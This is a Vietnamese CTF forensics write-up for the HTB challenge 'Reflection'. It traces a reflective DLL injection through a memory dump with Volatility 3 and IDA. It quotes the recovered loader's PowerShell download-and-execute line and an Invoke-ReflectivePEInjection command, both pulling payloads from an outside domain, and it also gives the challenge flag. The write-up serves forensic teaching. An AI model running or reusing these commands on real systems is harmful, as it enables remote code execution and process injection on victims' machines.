---
title: "Reflection"
description: "You and Miyuki have succeeded in dis-empowering Draeger's army in every possible way. Stopped their fuel-supply plan, arrested their ransomware gang, prevented..."
pubDate: 2026-05-27
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Medium"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Medium"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** một file memory dump tên `memory.raw`
* **Description:** Ta và Miyuki đã thành công làm suy yếu đội quân của Draeger theo mọi cách có thể: chặn kế hoạch tiếp nhiên liệu, bắt giữ nhóm ransomware của chúng, ngăn chặn các chiến dịch phishing quy mô lớn và hiểu sâu chiến thuật cũng như kỹ thuật của chúng. Giờ là lúc tung đòn quyết định. Mọi công tác chuẩn bị cuối cùng đã hoàn tất. Tất cả đều đang ở vị trí chờ tín hiệu. Nhiệm vụ này chỉ có thể thành công nếu giữ được yếu tố bất ngờ, nên tín hiệu phải được giữ bí mật cho tới cuối chiến dịch. Trong vài bước kiểm tra phút chót, ta phát hiện hành vi kỳ lạ trên PC của Miyuki. Chúng ta phải tìm ra liệu có ai đã xâm nhập vào máy của cô ấy trước khi quá muộn hay không. Nếu có, tín hiệu buộc phải thay đổi. Thời gian không còn nhiều và không được phép sai sót.
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
Đề cho một file memory dump, công cụ tối ưu nhất ở đây là Volatility; trong bài này cá nhân mình dùng `Volatility 3`.

Đầu tiên mình chạy `pstree` để xem cây tiến trình và thấy vài thứ khá thú vị:

```bash
vol -f memory.raw windows.pstree
```

![](/images/posts/reflection/pic1.png)

![](/images/posts/reflection/pic2.png)

Mình phát hiện `notepad.exe` PID 3244 được khởi chạy chỉ 7 giây trước `powershell.exe` PID 3424, khá là khả nghi. Nên mình thử dùng `grep` xem có script PowerShell độc hại nào trong memory dump không:

```bash
vol -f memory.raw windows.filescan | grep '.ps1'
```

![](/images/posts/reflection/pic3.png)

Đúng như mình nghĩ, có một file lạ tên `update.ps1` ở offset `0x3f4551c0`. Giờ mình carve file này ra để phân tích tiếp:

```bash
vol -f memory.raw windows.dumpfiles --physaddr=0x3f4551c0
```

![](/images/posts/reflection/pic4.png)

Script PowerShell này đóng vai trò làm loader. Nó tải một script PowerShell từ xa rồi thực hiện reflective DLL injection vào `notepad.exe`:

* Dòng đầu tiên:
```ps1
iex (New-Object net.webclient).Downloadstring('https://windowsliveupdater.com/sysdriver.ps1');
```
tạo một đối tượng .NET WebClient và dùng `DownloadString()` để tải script PowerShell từ xa `sysdriver.ps1`. Nội dung tải về sau đó được thực thi trực tiếp bằng `iex` (viết tắt của `Invoke-Expression`).

* Dòng thứ hai:
```ps1
Invoke-ReflectivePEInjection -PEUrl https://windowsliveupdater.com/winmgr.dll -ProcName notepad
```
gọi hàm `Invoke-ReflectivePEInjection`, thường gắn liền với `PowerSploit`. Hàm này có thể nạp một file PE (như DLL hoặc EXE) trực tiếp vào bộ nhớ. Tham số `-ProcName notepad` chỉ định hàm inject DLL vào tiến trình tên `notepad.exe`.

Vậy vai trò các tiến trình là:
* powershell.exe = tải script, tải DLL và thực hiện injection
* notepad.exe    = tiến trình nạn nhân bị inject DLL vào
* winmgr.dll     = payload DLL được nạp theo kiểu reflective vào notepad
 
![](/images/posts/reflection/pic5.png)

Giờ mình dùng `windows.malfind` với PID của `notepad` để trích xuất file khả nghi trong bộ nhớ của notepad.

Cách plugin **windows.malfind** hoạt động: nó quét cây **VAD** - `Virtual Address Descriptor` của một tiến trình và tìm các vùng nhớ private có quyền thực thi, vốn thường được tạo bởi các kỹ thuật process injection. `VAD` hiển thị dải địa chỉ bộ nhớ, ví dụ:
 
```bash 
  0x000b0000 - 0x000b3fff
  Protection: PAGE_EXECUTE_READWRITE
  PrivateMemory: True
```

* Thông thường các file `.dll` hợp lệ được map từ file trên ổ đĩa như `kernel32.dll`, `user32.dll` hay `notepad.exe`. Các vùng nhớ này thường gắn với image và có đường dẫn file rõ ràng.

* Injection thì khác. Attacker thường thực hiện các bước như:
  * VirtualAllocEx      -> cấp phát bộ nhớ bên trong một tiến trình khác
  * WriteProcessMemory  -> ghi shellcode hoặc dll vào vùng nhớ đó
  * CreateRemoteThread  -> thực thi mã từ vùng nhớ vừa inject

* Kết quả là tiến trình mục tiêu sẽ chứa một vùng nhớ có các đặc điểm đáng ngờ:
  * Private memory
  * Có quyền thực thi (Executable permission)
  * Không được map từ một file hợp lệ trên ổ đĩa
  * Chứa các byte trông giống mã máy hoặc PE header

* `malfind` duyệt qua các VAD của tiến trình và tìm các pattern khả nghi như `PAGE_EXECUTE_READWRITE`, `PAGE_EXECUTE_WRITECOPY`, `PAGE_EXECUTE_READ`, `PrivateMemory = True`, ...

Quay lại bài, mình chạy:
```bash
vol -f memory.raw -o malfind_3244 windows.malfind --pid 3244 --dump
```

![](/images/posts/reflection/pic6.png)

Trên máy mình, `malfind` bị crash khi hiển thị cột disassembly do lỗi `Capstone`. Nên mình thêm tham số `--dump` để Volatility lưu VAD khả nghi xuống ổ đĩa.

![](/images/posts/reflection/pic7.png)

Vì `strings` chỉ xác nhận bản dump là một dll và hiện các import như `WinExec` chứ không lộ flag trực tiếp, mình dùng IDA decompile binary này. Chương trình chỉ có 3 hàm nên mình nhanh chóng tìm thấy flag bị mã hóa nằm trong một lệnh PowerShell:

![](/images/posts/reflection/pic8.png)

![](/images/posts/reflection/pic9.png)

### 3. Solution
1. **Kết quả:** Flag là `HTB{dlls_c4n_b3_h4rd_t0_f1nd}`
